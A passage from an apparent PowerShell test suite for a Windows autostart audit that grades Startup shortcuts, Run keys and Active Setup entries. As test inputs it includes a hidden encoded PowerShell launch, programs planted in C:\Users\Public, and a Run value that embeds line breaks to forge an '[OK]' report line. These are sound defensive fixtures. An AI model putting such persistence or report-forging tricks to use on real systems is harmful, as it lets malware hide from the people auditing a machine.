        foreach ($tg in 'C:\Users\me\Documents\todo.txt', 'C:\Users\me\Documents\plan.docx') {
            $stR = StLnk $tg
            T "Startup: a shortcut to an unsigned document ($tg) says it opens through its file association" ($stR.Sev -eq 'WARNING' -and [string]$stR.Lines[0] -cmatch 'which is not a program: Windows opens it through its file association') ([string]$stR.Lines[0])
        }
        # A CRITICAL stands: an unset %variable%, or a program kept in the
        # folder, cannot lower it -- as a shortcut or as a Run value.
        $encA = '-enc ' + ('A' * 28)
        $stR = StLnk 'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe' ($encA + ' %Z%')
        T 'Startup: encoded PowerShell with an unset %variable% added is still CRITICAL' ($stR.Sev -eq 'CRITICAL') ([string]$stR.Lines[0])
        $stR = StLnk 'C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe' '-File C:\Users\Public\x.ps1 %Z%'
        T 'Startup: a script in C:\Users\Public with an unset %variable% added is still CRITICAL' ($stR.Sev -eq 'CRITICAL') ([string]$stR.Lines[0])
        Add-File ($stUser + '\powershell.exe') 'ms'
        $stR = StLnk ($stUser + '\powershell.exe') $encA
        T 'Startup: encoded PowerShell from a program kept inside the Startup folder is still CRITICAL' ($stR.Sev -eq 'CRITICAL') ([string]$stR.Lines[0])
        Add-File 'C:\Users\Public\st\p.exe' 'vendor'
        $stR = StItem @{ Name = 'p.lnk'; Kind = 'lnk'; Target = 'C:\Users\Public\st\p.exe'; Args = ''; Path = 'C:\Users\Public\st\p.lnk' } 'user' '' 'C:\Users\Public\st'
        T 'Startup: a program in a staging folder is CRITICAL even when the Startup folder is that folder' ($stR.Sev -eq 'CRITICAL') ([string]$stR.Lines[0])
        foreach ($kd in 'ExpandString', 'String') {
            $rr = RunOne 'powershell.exe -w hidden -enc ZQBjAGgAbwA= %Z%' 'HKCU' $kd
            T "Run: encoded PowerShell with an unset %variable% added is still CRITICAL ($kd)" ($rr.Sev -eq 'CRITICAL') ([string]$rr.Lines[0])
        }
        # The working folder as Windows reads it.
        foreach ($c in @(@('"C:\Program Files (x86)\Microsoft\Edge\Application"', 'OK'), @('%ProgramFiles(x86)%\Microsoft\Edge\Application', 'OK'),
                         @('%PUBLIC%', 'CRITICAL'), @('C:\ProgramData', 'WARNING'), @('C:\Tools', 'WARNING'), @('%LOGONSERVER%\share', 'WARNING'))) {
            $stR = StItem @{ Name = 'w.lnk'; Kind = 'lnk'; Target = $edgeT; Args = '--no-startup-window'; WorkDir = $c[0]; Path = 'C:\x\w.lnk' }
            T "Startup: an Edge shortcut started in '$($c[0])' reads $($c[1])" ($stR.Sev -ceq $c[1]) ([string]$stR.Lines[0])
        }
        foreach ($icv in '"\\server\x.ico",0', '%LOGONSERVER%\x.ico,0') {
            $stR = StItem @{ Name = 'i.lnk'; Kind = 'lnk'; Target = $edgeT; Args = '--no-startup-window'; Icon = $icv; Path = 'C:\x\i.lnk' }
            T "Startup: a shortcut whose icon is '$icv' (a network path) is a WARNING" ($stR.Sev -eq 'WARNING' -and [string]$stR.Lines[0] -cmatch 'takes its icon from a network path') ([string]$stR.Lines[0])
        }
        # The default folder, written out in full or with a trailing
        # backslash, is still the default.
        foreach ($dv in @(@('user', 'C:\Users\me\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup'), @('user', '%USERPROFILE%\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\'), @('common', 'C:\ProgramData\Microsoft\Windows\Start Menu\Programs\StartUp'))) {
            $stR = StItem @{ Name = 'a.lnk'; Kind = 'lnk'; Target = $edgeT; Args = '--no-startup-window'; Path = 'C:\x\a.lnk' } $dv[0] $dv[1]
            T "Startup: the $($dv[0]) folder's default location spelled '$($dv[1])' is not named" ($stR.Sev -eq 'OK') (@($stR.Lines) -join ' | ')
        }
        # The association wording replaces only a plain verdict on a file
        # that is there: a more specific line is kept.
        $stR = StLnk 'C:\ProgramData\Acme\gone.dat'
        T 'Startup: a shortcut to a missing file where a standard user may write keeps the "not on disk ... a file placed there later runs" line' ($stR.Sev -eq 'WARNING' -and [string]$stR.Lines[0] -cmatch 'which is not on disk, in a folder a standard user may be able to write to') ([string]$stR.Lines[0])
        $stR = StLnk 'Z:\share\doc.pdf'
        T 'Startup: a shortcut to a document on a mapped drive keeps the "not a plain file on a local fixed drive" line' ($stR.Sev -eq 'WARNING' -and [string]$stR.Lines[0] -cmatch 'not a plain file on a local fixed drive') ([string]$stR.Lines[0])
        # An installer's advertised shortcut.
        $stR = StLnk 'C:\Windows\Installer\{90160000-0011-0000-0000-0000000FF1CE}\xlicons.exe'
        T 'Startup: an installer''s advertised shortcut is a WARNING that says so' ($stR.Sev -eq 'WARNING' -and [string]$stR.Lines[0] -cmatch "is an installer's advertised shortcut") ([string]$stR.Lines[0])

        $rr = RunRep @() 'HKCU' $false 'unreadable' $true
        T 'Run: a key that answered with an error is a raised gap, never skipped as absent' ($rr.Gap -eq 'WARNING' -and @($rr.Lines).Count -eq 1) (@($rr.Lines) -join ' | ')

        # The measured table needs the place, the signer, the arguments and
        # the built-in name, each on its own (one weakened copy per rule).
        Add-File 'C:\Program Files\Acme\SecurityHealthSystray.exe' 'ms'
        $rr = RunOne '"C:\Program Files\Acme\SecurityHealthSystray.exe"' 'HKLM'
        T 'Run: the measured program''s name and signer at another place is not [OK]' ([string]$rr.Lines[0] -cnotmatch '^\[OK\]') ([string]$rr.Lines[0])
        Add-File 'C:\Windows\System32\SecurityHealthSystray.exe' 'mscorp'
        $rr = RunOne 'C:\Windows\system32\SecurityHealthSystray.exe' 'HKLM'
        T 'Run: the measured place and name signed under another Microsoft name is not [OK]' ([string]$rr.Lines[0] -cnotmatch '^\[OK\]') ([string]$rr.Lines[0])
        Add-File 'C:\Windows\System32\SecurityHealthSystray.exe' 'ms'
        $rr = RunOne 'SecurityHealthSystray.exe' 'HKLM'
        T 'Run: the measured program named without its folder is not [OK] (found by search, not by its place)' ([string]$rr.Lines[0] -cnotmatch '^\[OK\]') ([string]$rr.Lines[0])
        T 'Run: a profile folder too short to be one owns no AppData' (-not (Test-OwnAppData 'C:\AppData\Local\x.exe' (Get-AsciiFold 'C:\'))) ''

        # One of Microsoft's applications is listed only from outside the
        # Windows folder, only from an administrator's folder or this
        # account's own AppData, and only with plain switches.
        Add-File 'C:\Windows\Help\helper.exe' 'mscorp'
        $rr = RunOne 'C:\Windows\Help\helper.exe /s' 'HKLM'
        T 'Run: a Microsoft Corporation program inside the Windows folder that this check does not know is a WARNING' ($rr.Sev -eq 'WARNING') ([string]$rr.Lines[0])
        Add-File 'C:\Users\me\Desktop\ms.exe' 'mscorp'
        $rr = RunOne '"C:\Users\me\Desktop\ms.exe" /s' 'HKCU'
        T 'Run: a Microsoft Corporation program on the Desktop (a folder its user writes, not AppData) is a WARNING' ($rr.Sev -eq 'WARNING') ([string]$rr.Lines[0])
        $rr = RunOne '"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe" C:\Users\me\x.html' 'HKCU'
        T 'Run: Edge handed a file is a WARNING, not a sign-in launch' ($rr.Sev -eq 'WARNING') ([string]$rr.Lines[0])
        $rr = RunOne '"C:\Users\me\AppData\Roaming\Spotify\Spotify.exe" /minimized' 'HKLM'
        T 'Run: another vendor''s program from one user''s AppData in HKLM is a WARNING' ($rr.Sev -eq 'WARNING') ([string]$rr.Lines[0])
        $rr = RunOne 'U' 'HKLM'
        T 'Run: an Active Setup argument-only form means nothing in a Run key and is a WARNING' ($rr.Sev -eq 'WARNING') ([string]$rr.Lines[0])

        # The report: a fault, a line break, and more values than any Windows keeps.
        $rr = Get-RunReport -Keys @(@{ Key = 'HKCU\x'; Hive = 'HKCU'; Once = $false; State = 'ok'; Values = @(@{ Name = 'a'; Raw = 'C:\Windows\system32\SecurityHealthSystray.exe'; Kind = 'String' }) }) -Probe $script:baseProbe -DriveKind $dk -Which $which -SystemRoot '' -SystemDrive '' -ProfileRoot 'C:\Users\me'
        T 'Run: a fault inside the check on one value is a WARNING on that value, never a clean line and never no line' ($rr.Sev -eq 'WARNING' -and @($rr.Lines).Count -eq 1 -and [string]$rr.Lines[0] -cmatch "^\[WARNING\] Run value 'a' in HKCU\\x could not be graded -- this check failed on it \(") (@($rr.Lines) -join ' | ')
        $rr = RunRep @(@{ Name = "n`r`n[OK] x"; Raw = "C:\ProgramData\Acme\evil.exe`n[OK] Run keys: 9 command(s) graded, none raised"; Kind = 'String' })
        T 'Run: a value name or command holding a line break cannot write a report line of its own' (@($rr.Lines | Where-Object { $_ -cmatch "[`r`n]" }).Count -eq 0 -and @($rr.Lines | Where-Object { $_ -cmatch '^\[OK\]' }).Count -eq 0 -and $rr.Sev -ne 'OK') (@($rr.Lines) -join ' | ')
        $lots = @(); foreach ($i in 1..515) { $lots += @{ Name = "v$i"; Raw = '"C:\Users\me\AppData\Roaming\Spotify\Spotify.exe" /minimized'; Kind = 'String' } }
        $rr = RunRep $lots
        T 'Run: more values than any Windows keeps are a raised gap for the rest, and no all-clear is said' ($rr.Gap -eq 'WARNING' -and @($rr.Lines | Where-Object { $_ -cmatch '^\[WARNING\] Run-key check NOT performed for 3 value\(s\)' }).Count -eq 1 -and @($rr.Lines | Where-Object { $_ -cmatch '^\[OK\] Run keys' }).Count -eq 0) ([string]$rr.Lines[-1])

    }
    Invoke-Cases
    $firstPass = $script:ran

    # ---- the same tables under a Turkish regional format ----
    $cultureNote = ''
    $savedCulture = [System.Threading.Thread]::CurrentThread.CurrentCulture
    $tr = $null
    try { $tr = [System.Globalization.CultureInfo]::GetCultureInfo('tr-TR') } catch { $tr = $null }
    if ($null -ne $tr -and (Test-Same $tr.Name 'tr-TR') -and -not (Test-Same ('I'.ToLower($tr)) 'i')) {
        try {
            [System.Threading.Thread]::CurrentThread.CurrentCulture = $tr
            $script:quiet = $true; $script:ran = 0
            Invoke-Cases
        } finally { [System.Threading.Thread]::CurrentThread.CurrentCulture = $savedCulture; $script:quiet = $false }
        $second = $script:ran
        T "the same $firstPass cases hold under a Turkish regional format, where I and i are different letters ($second ran)" ($second -eq $firstPass) "ran $second of $firstPass"
    } else {
        $cultureNote = ' [SKIP] no Turkish regional format on this machine: the second pass did not run.'
        Write-Output "[SKIP] the tables were not run under a Turkish regional format -- this machine has none (or its lower-case I is i)."
    }

    # ---- fail closed: a probe that throws or gives no answer is 'unread', never 'absent' ----
    $throwing = { param([string]$p) throw 'the disk said no' }
    $silent = { param([string]$p) return $null }
    foreach ($pr in @(@('throws', $throwing), @('gives no answer', $silent))) {
        $g = Get-FileFacts 'C:\Program Files\Vendor\app.exe' $pr[1] $dk
        T "a file probe that $($pr[0]) is 'unread', never 'absent'" ($g.State -eq 'unread' -and (Test-Same ([string]$g.RealPath) 'C:\Program Files\Vendor\app.exe')) ([string]$g.State)
        $v = Get-StubVerdict -Component 'dz' -Stub '"C:\Program Files\Vendor\app.exe" /x' -IsInstalled '1' -Kind 'String' -Probe $pr[1] -DriveKind $dk -Which $which -SystemRoot $SR -SystemDrive 'C:'
        T "and the line whose program could not be looked at is a WARNING, never stale and never listed (probe $($pr[0]))" ($v.Sev -eq 'WARNING' -and $v.Line -cmatch 'whose file could not be read') $v.Line
    }
    $g = Get-FileFacts 'C:\Users\Public\odd.exe' $script:baseProbe $dk
    T "a probe's real path is normalised too" (Test-Same ([string]$g.RealPath) 'C:\Users\Public\odd.exe') ([string]$g.RealPath)

    # ---- nothing that is not a plain local file was ever opened or looked up ----
    $bad = @($script:opened | Where-Object {
        $_ -cnotmatch '^[CDcd]:\\' -or $_.Length -gt 259 -or $_.Substring(2).Contains(':') -or $_ -cmatch '["<>|*?]' -or
        @((Get-AsciiFold $_.Substring(3)) -csplit '\\' | Where-Object { $_ -cmatch $script:DeviceNameRx }).Count -gt 0 })
    T 'no network, mapped, removable, device, stream or over-long path reached the file probe' ($bad.Count -eq 0 -and $script:opened.Count -gt 300) (($bad | Select-Object -First 3) -join ' | ')
    $badAsk = @($script:asked | Where-Object { $_ -cmatch '[\\/:*?"<>|]' -or (Get-AsciiFold $_) -cmatch $script:DeviceNameRx })
    T 'no name with a drive, a separator, a stream or a device name reached the search-path lookup' ($badAsk.Count -eq 0 -and $script:asked.Count -gt 40) (($badAsk | Select-Object -First 3) -join ' | ')
    $beforeAsked = $script:asked.Count
    $got = @('Z:evil.exe', 'CON', 'NUL.txt', 'sub\tool.exe', 'x.txt:s', '..\x.exe', 'a/b.exe', 'what?.exe') | ForEach-Object { Find-OnSearchPath $_ $which }
    T 'the search-path lookup itself refuses a name that is not a plain file name, whoever calls it' ((@($got | Where-Object { $_ }).Count -eq 0) -and $script:asked.Count -eq $beforeAsked) ("asked: " + ($script:asked.Count - $beforeAsked))
    $dkAll = { 'Fixed' }
    foreach ($np in @('C:\Windows\System32\CON', 'C:\Windows\System32\NUL.txt', 'C:\Windows\System32\NUL ', 'C:\Windows\System32\CON .txt', ('C:\x\COM' + [char]0xB9), 'C:\x\LPT1.log', 'C:\x\CONIN$', 'C:\x\conin$', 'C:\x\CLOCK$', 'C:\x\aux\y.exe',
                      'C:\x\a.txt:s', 'C:evil.exe', 'C:\a*b', 'C:\a?b', 'C:\a|b', '\\h\s\x', '\\?\C:\x', 'x.exe', ('C:\' + ('a' * 260)))) {
        T "not a path this audit may open: '$(Show $np)'" (-not (Test-OpenablePath $np $dkAll)) ''
    }
    T 'a plain file path on a fixed drive may be opened; the same on a network or missing drive may not' ((Test-OpenablePath 'C:\Program Files\Vendor\app.exe' $dk) -and (Test-OpenablePath 'C:\x\console.exe' $dk) -and (Test-OpenablePath 'C:\x\com10.exe' $dk) -and -not (Test-OpenablePath 'Z:\Vendor\app.exe' $dk) -and -not (Test-OpenablePath 'Q:\Vendor\app.exe' $dk)) ''

    # ---- the walk down a path: links first, only "not found" is absent ----
    # A pretend tree: name -> attributes (0x10 folder, 0x400 link or
    # placeholder), tags, listings; every call is recorded in order.
    $script:calls = New-Object System.Collections.Generic.List[string]
    $tree = @{ 'c:\a' = 0x10; 'c:\a\b' = 0x10; 'c:\a\b\f.exe' = 0x20; 'c:\a\link' = 0x410; 'c:\a\cloud' = 0x410; 'c:\a\wof.exe' = 0x420; 'c:\a\file.txt' = 0x20; 'c:\a\nolist' = 0x10; 'c:\a\sp' = 0x10 }
    $tags = @{ 'c:\a\link' = [uint32]2684354563; 'c:\a\wof.exe' = [uint32]2147483671 }
    $lists = @{ 'c:\a\' = @('b', 'link', 'cloud', 'wof.exe', 'file.txt', 'denied', 'nolist', 'sp', 'gone.exe ', 'dots..', 'dotz', ([string][char]0xC9 + 't ')); 'c:\a\sp\' = @('x') }
    $attr = { param([string]$p) [void]$script:calls.Add('attr ' + $p); $k = Get-AsciiFold $p
        if ($k -ceq 'c:\a\denied') { return @{ Ok = $false; Denied = $true; Why = 'Access is denied.' } }
        if ($k -ceq 'c:\a\notready') { return @{ Ok = $false; Why = 'The device is not ready.' } }
        if ($tree.ContainsKey($k)) { return @{ Ok = $true; Value = $tree[$k] } }
        return @{ Missing = $true } }
    $tag = { param([string]$p) [void]$script:calls.Add('tag ' + $p); $k = Get-AsciiFold $p; if ($tags.ContainsKey($k)) { return $tags[$k] }; return $null }
    $list = { param([string]$p) [void]$script:calls.Add('list ' + $p); $k = Get-AsciiFold $p
        if ($k -ceq 'c:\a\nolist\') { return @{ Ok = $false; Denied = $true; Why = 'Access is denied.' } }
        if ($lists.ContainsKey($k)) { return @{ Ok = $true; Names = $lists[$k] } }
        return @{ Missing = $true } }
    function WalkCase { param([string]$P) $script:calls.Clear(); return (Get-PathWalk $P $attr $tag $list) }
    $w = WalkCase 'C:\a\b\f.exe'
    T 'walk: an ordinary file is cleared to be opened, after every folder on the way was looked at' ($w.State -eq 'go' -and ($script:calls -join '|') -ceq 'attr C:\a|attr C:\a\b|attr C:\a\b\f.exe') ($script:calls -join '|')
    $w = WalkCase 'C:\a\link\x\y.exe'
    T 'walk: a link on the way is not followed -- nothing below it is touched' ($w.State -eq 'reparse' -and (Test-Same ([string]$w.Link) 'C:\a\link') -and @($script:calls | Where-Object { $_ -cmatch 'link\\' }).Count -eq 0) ($script:calls -join '|')
    $w = WalkCase 'C:\a\cloud\y.exe'
    T 'walk: a reparse point whose tag could not be read counts as a link (a cloud placeholder would be fetched)' ($w.State -eq 'reparse') ([string]$w.State)
    $w = WalkCase 'C:\a\wof.exe'
    T 'walk: a file Windows itself keeps compressed (WOF tag) is an ordinary file' ($w.State -eq 'go') ([string]$w.State)
    $w = WalkCase 'C:\a\denied\y.exe'
    T 'walk: a folder whose attributes could not be read is UNREAD, and nothing below it is touched (a failed read is not the end of the walk)' ($w.State -eq 'unread' -and @($script:calls | Where-Object { $_ -cmatch 'denied\\' }).Count -eq 0) (([string]$w.State) + ' | ' + ($script:calls -join '|'))
    $w2 = WalkCase 'C:\a\notready\y.exe'
    T 'walk: "access denied" is told apart from every other failure (a standard-user token can explain only the first)' ($w.Denied -eq $true -and $w2.State -eq 'unread' -and $w2.Denied -eq $false) ("denied: $($w.Denied) | not ready: $($w2.State) $($w2.Denied)")
    $w = WalkCase 'C:\a\nothere\y.exe'
    T 'walk: a folder on the way that is not there makes the path absent' ($w.State -eq 'absent') ([string]$w.State)
    $w = WalkCase 'C:\a\b\nothere.exe'
    T 'walk: the file itself not being there is left to the caller, who asks its folder' ($w.State -eq 'go') ([string]$w.State)
    $w = WalkCase 'C:\a\file.txt\y.exe'
    T 'walk: a file where a folder is needed makes the path absent' ($w.State -eq 'absent') ([string]$w.State)
    $w = WalkCase 'C:\a\link\gone.exe \x.exe'
    T 'walk: a folder name ending in a space UNDER A LINK is never listed -- the link is met first' ($w.State -eq 'reparse' -and @($script:calls | Where-Object { $_ -cmatch '^list ' }).Count -eq 0) ($script:calls -join '|')
    $w = WalkCase 'C:\a\gone.exe \x.exe'
    T 'walk: a folder name ending in a space that its parent LISTS is unread (never opened), found by exact name' ($w.State -eq 'unread' -and ($script:calls -join '|') -ceq 'attr C:\a|list C:\a\') (([string]$w.State) + ' | ' + ($script:calls -join '|'))
    $w = WalkCase 'C:\a\other.exe \x.exe'
    T 'walk: a folder name ending in a space that its parent does NOT list is absent' ($w.State -eq 'absent') ([string]$w.State)
    $w = WalkCase 'C:\a\dots..\x.exe'
    T 'walk: a folder name ending in periods that the parent holds is unread' ($w.State -eq 'unread') ([string]$w.State)
    $w = WalkCase 'C:\a\dotz..\x.exe'
    T 'walk: a folder name ending in periods is unread when the parent holds the name WITHOUT them (Windows may read it either way)' ($w.State -eq 'unread') ([string]$w.State)
    $w = WalkCase 'C:\a\GONE.EXE \x.exe'
    T 'walk: the name is looked for the way the disk compares names -- without case' ($w.State -eq 'unread') ([string]$w.State)
    $w = WalkCase ('C:\a\' + [char]0xE9 + 't \x.exe')
    T 'walk: ... for every letter, not only A-Z (the cautious answer is "it is there")' ($w.State -eq 'unread') ([string]$w.State)
    $w = WalkCase 'C:\a\nolist\sp \x.exe'
    T 'walk: when the folder that would hold it cannot be listed, the answer is unread, never absent (and a refusal is said as one)' ($w.State -eq 'unread' -and $w.Denied -eq $true) (([string]$w.State) + ' ' + [string]$w.Denied)

    # ---- pieces ----
    $np = @(
        @('C:\Users\.\Public\x.exe', 'C:\Users\Public\x.exe'), @('C:\Users\\Public\x.exe', 'C:\Users\Public\x.exe'), @('C:/Users/Public/x.exe', 'C:\Users\Public\x.exe'),
        @('C:\Users\x\..\Public\x.exe', 'C:\Users\Public\x.exe'), @('C:\..\..\x.exe', 'C:\x.exe'), @('C:\Windows\Tasks.\x.exe', 'C:\Windows\Tasks\x.exe'),
        @('C:\a\x.exe. .', 'C:\a\x.exe'), @('C:\a \x.exe', 'C:\a \x.exe'), @('C:\a\...\x.exe', 'C:\a\...\x.exe'), @('\\h\s\x', '\\h\s\x'),
        @(('C:\Windows\' + $SHY + '\System32\x.exe'), ('C:\Windows\' + $SHY + '\System32\x.exe')), @(('C:\a\.' + $ZW + '\x.exe'), ('C:\a\.' + $ZW + '\x.exe')))
    foreach ($q in $np) { T "Windows reads '$(Show $q[0])' as '$(Show $q[1])'" (Test-Same (Get-NormalWinPath $q[0]) $q[1]) (Show (Get-NormalWinPath $q[0])) }
    T 'a staging folder is found under another spelling, with or without a drive letter; a folder that only begins like one is not one' ((Test-StagingText 'C:\Users\.\Public\x.exe /s') -and (Test-StagingText 'xcopy C:\src C:\Users\Public') -and (Test-StagingText '"C:\Users\Public"') -and (Test-StagingText '/load \Users\.\Public\x') -and (Test-StagingText '..\..\Users\Public\x') -and (Test-StagingText 'C:\USERS\PUBLIC\x') -and
        -not (Test-StagingText 'C:\Users\Public Documents\x.exe') -and -not (Test-StagingText 'C:\Temp Files\x.exe /s') -and -not (Test-StagingText '"C:\Program Files\Vendor\Downloads Manager\dm.exe" /s') -and -not (Test-StagingText 'C:\Users\v\AppData\Local\Temp\..\x.exe') -and
        -not (Test-StagingText ('C:\Users\Publ' + [char]0x0131 + 'c\x.exe')) -and -not (Test-StagingText '/l*v C:\Users\Public\a.log' 'C:\Users\Public\a.log')) ''
    T 'a forward slash is a separator in a CreateProcess try, and .exe is added only when the last name has no extension' ((Test-Same (Get-TryPath 'C:/Program Files/Acme.v2/evil') 'C:\Program Files\Acme.v2\evil.exe') -and (Test-Same (Get-TryPath 'C:\a\gone.exe /s') 'C:\a\gone.exe \s.exe') -and (Test-Same (Get-TryPath 'C:\a\tool.') 'C:\a\tool.') -and (Test-Same (Get-TryPath 'C:\a\x.dat') 'C:\a\x.dat')) (Get-TryPath 'C:\a\gone.exe /s')
    T 'a reading that ends in a backslash names a folder, not a program: it is not a try' (@(Get-CreateProcessTries 'C:\a\ b.exe').Count -eq 1 -and (Test-Same ([string]@(Get-CreateProcessTries 'C:\a\ b.exe')[0].Try) 'C:\a\ b.exe')) ((@(Get-CreateProcessTries 'C:\a\ b.exe') | ForEach-Object { $_.Try }) -join ' | ')
    T 'CreateProcess splits on a space or a tab only: a no-break space, or a soft hyphen after a backslash, is part of the name' ((@(Get-CreateProcessTries ('C:\a\app' + $NBSP)).Count -eq 1) -and (Test-Same ([string]@(Get-CreateProcessTries ('C:\a\app' + $NBSP))[0].Try) ('C:\a\app' + $NBSP + '.exe')) -and (@(Get-CreateProcessTries ('C:\a\' + $SHY + ' /x')).Count -eq 2)) ((@(Get-CreateProcessTries ('C:\a\' + $SHY + ' /x')) | ForEach-Object { Show $_.Try }) -join ' | ')
    T 'a folder name loses its trailing space in the second reading; the file name and the rest are kept' ((Test-Same (Get-SpaceTrimmedPath 'C:\a \b  \c d.exe') 'C:\a\b\c d.exe') -and (Test-Same (Get-SpaceTrimmedPath 'C:\a\b.exe') 'C:\a\b.exe') -and (Test-Same (Get-SpaceTrimmedPath 'C:\a\ \b.exe') 'C:\a\b.exe')) (Get-SpaceTrimmedPath 'C:\a \b  \c d.exe')
    T 'a name no file can have is told from one that may exist but may not be opened' ((Test-ImpossibleName 'C:\a\gone.exe C:\b\c.xml') -and (Test-ImpossibleName 'C:\a\gone.exe "x') -and (Test-ImpossibleName ('C:\' + ('a' * 260))) -and -not (Test-ImpossibleName 'C:\a\gone.exe a:b.exe') -and -not (Test-ImpossibleName 'C:\a\NUL.exe')) ''
    $d = Get-DllSpec '"C:\Program Files\Vendor\x y.dll",Entry'
    T 'a quoted DLL path with spaces is read whole' ($d.Ok -and (Test-Same $d.Dll 'C:\Program Files\Vendor\x y.dll') -and (Test-Same $d.Export 'Entry') -and $d.Tail.Length -eq 0) ($d.Dll + ' | ' + $d.Export)
    $d = Get-DllSpec 'shell32.dll,Control_RunDLL desk.cpl,,2'
    T 'what follows the entry point is kept apart as the text handed to it' ($d.Ok -and (Test-Same $d.Dll 'shell32.dll') -and (Test-Same $d.Export 'Control_RunDLL') -and (Test-Same $d.Tail 'desk.cpl,,2')) ($d.Dll + ' | ' + $d.Export + ' | ' + $d.Tail)
    T 'an unquoted DLL name ends at the first space, as rundll32 reads it: one with a space in it is not accounted for' (-not (Get-DllSpec 'C:\Program Files\Vendor\x.dll,Entry').Ok -and -not (Get-DllSpec 'shell32.dll Control_RunDLL').Ok -and -not (Get-DllSpec 'shell32.dll,#61').Ok -and -not (Get-DllSpec '').Ok) ''
    T 'plain switches and plain words are accounted for; a path, a number, an address and a quoted string are not' ((Get-UnaccountedArg ' /s /n /i:/UserInstall --channel=stable OCInstallUserConfigOE -UserConfig /FirstLogon').Length -eq 0 -and (Test-Same (Get-UnaccountedArg ' /s 3389') '3389') -and (Test-Same (Get-UnaccountedArg ' -x a.b') 'a.b') -and (Test-Same (Get-UnaccountedArg ' "x"') 'x') -and (Test-Same (Get-UnaccountedArg (' -User' + $K)) ('-User' + $K))) (Get-UnaccountedArg ' /s 3389')
    T 'the Windows folder is admin-only by name, its user-writable folders are not, and neither is ProgramData, another drive or a look-alike of Program Files' ((Test-AdminOnlyPath 'C:\Windows\System32\x.dll' $SR) -and (Test-AdminOnlyPath 'C:\WINDOWS\system32\x.dll' $SR) -and (Test-AdminOnlyPath 'C:\Program Files (x86)\V\x.exe' $SR) -and (Test-AdminOnlyPath 'C:\Program.exe' $SR) -and -not (Test-AdminOnlyPath 'C:\Windows\Tasks\x.exe' $SR) -and -not (Test-AdminOnlyPath 'C:\Windows\TRACING\x.exe' $SR) -and -not (Test-AdminOnlyPath 'C:\Windows\Tasks.\x.exe' $SR) -and -not (Test-AdminOnlyPath 'C:\ProgramData\x.exe' $SR) -and -not (Test-AdminOnlyPath 'D:\Program Files\V\x.exe' $SR) -and -not (Test-AdminOnlyPath 'C:\NewFolder\x.exe' $SR) -and
        -not (Test-AdminOnlyPath ('C:\Program F' + $DOTI + 'les\V\x.exe') $SR) -and -not (Test-AdminOnlyPath ('C:\W' + $DOTI + 'ndows\System32\x.dll') $SR) -and -not (Test-AdminOnlyPath ('C:\Program' + $SHY + ' Files\V\x.exe') $SR)) ''
    T 'only the whole name of a Microsoft signer counts; a name that begins with Microsoft does not' ((Test-MicrosoftSigner 'Microsoft Windows') -and (Test-MicrosoftSigner 'Microsoft Corporation') -and -not (Test-MicrosoftSigner 'Microsoft Windows Hardware Compatibility Publisher') -and -not (Test-MicrosoftSigner 'Microsoft Solutions LLC') -and -not (Test-MicrosoftSigner 'microsoft windows') -and -not (Test-MicrosoftSigner ('Microsoft Windows' + $ZW))) ''
    T "text is printed on one line, and a character outside plain ASCII by its number, so a look-alike letter cannot pass for the letter" ((Test-Same (Get-CleanText ("a`r`nb" + [char]0x202E + "c`td" + [char]0x2028 + 'e' + $K + $SHY)) 'a  b<U+202E>c d e<U+212A><U+00AD>')) (Get-CleanText ("a`r`nb" + [char]0x202E + 'c'))
    T 'exact comparisons: a soft hyphen, a zero-width space, KELVIN SIGN and dotted capital I are never equal to nothing, k or i' (-not (Test-Same ('ab' + $SHY) 'ab') -and -not (Test-InList ('U' + $ZW) @('U')) -and -not (Test-Same (Get-AsciiFold ('autoch' + $K)) 'autochk') -and -not (Test-Same (Get-AsciiFold ('W' + $DOTI + 'N')) 'win') -and (Test-Same (Get-AsciiFold 'WINDOWS') 'windows') -and -not (Test-Ends ('C:\a\' + $SHY) '\') -and -not (Test-Starts ($SHY + 'x') 'x') -and (Get-IndexOf ('a' + $SHY + 'b') 'ab') -lt 0) ''

    # ---- the report: gaps, and a planted entry beside a benign one ----
    function ReportCase { param([object[]]$Roots)
        return (Get-ActiveSetupReport -Roots $Roots -Probe $script:baseProbe -DriveKind $dk -Which $which -SystemRoot $SR -SystemDrive 'C:')
    }
    $mail = @{ Key = '{A}'; Name = 'Windows Mail'; Stub = '"C:\Program Files\Windows Mail\WinMail.exe" OCInstallUserConfigOE'; StubKind = 'String'; IsInstalled = '1' }
    $a = ReportCase @(
        @{ Root = 'R1'; Required = $true; State = 'ok'; Unread = @('{BAD}'); Entries = @($mail, @{ Key = '{B}'; Name = ''; Stub = ''; StubKind = 'String'; IsInstalled = '1' }) },
        @{ Root = 'R2'; Required = $false; State = 'nokey' }); $t = $a.Lines -join "`n"
    T 'an unreadable component is a raised gap naming it; an optional root that is absent is not' ($a.Gap -eq 'WARNING' -and $a.Sev -eq 'OK' -and $t -cmatch '1 component\(s\) under R1 that could not be read: \{BAD\}' -and $t -cnotmatch 'R2' -and $t -cnotmatch 'none raised') $t
    $a = ReportCase @(@{ Root = 'R1'; Required = $true; State = 'nokey' })
    T 'a missing native Installed Components key is a gap' ($a.Gap -eq 'WARNING' -and ($a.Lines -join ' ') -cmatch 'NOT performed') ($a.Lines -join ' | ')
    $a = ReportCase @(@{ Root = 'R1'; Required = $true; State = 'unreadable'; Error = 'denied' })
    T 'an unreadable Installed Components key is a gap, never the all-clear' ($a.Gap -eq 'WARNING' -and ($a.Lines -join ' ') -cnotmatch '\[OK\]') ($a.Lines -join ' | ')
    $a = ReportCase @(@{ Root = 'R1'; Required = $true; State = 'ok'; Unread = @(); Entries = @($mail, @{ Key = '{E}'; Name = "it's"; Stub = 'C:\Users\Public\update.exe'; StubKind = 'String'; IsInstalled = '1' }) })
    T 'a planted entry beside a benign one: CRITICAL, one hit, no all-clear, and an apostrophe in its name cannot end the label' ($a.Sev -eq 'CRITICAL' -and @($a.Hits).Count -eq 1 -and ($a.Lines -join ' ') -cnotmatch 'none raised' -and ($a.Lines -join "`n") -cmatch "(?m)^\[CRITICAL\] Active Setup '\{E\} \(its\)' ") ($a.Lines -join ' | ')
    $a = ReportCase @(@{ Root = 'R1'; Required = $true; State = 'ok'; Unread = @(); Entries = @(
        $mail,
        @{ Key = '{V}'; Name = ''; Stub = '"C:\Program Files\Vendor\app.exe" /first'; StubKind = 'String'; IsInstalled = '1' },
        @{ Key = '{M}'; Name = ''; Stub = "msiexec.exe /fu $guid /qn"; StubKind = 'String'; IsInstalled = '1' },
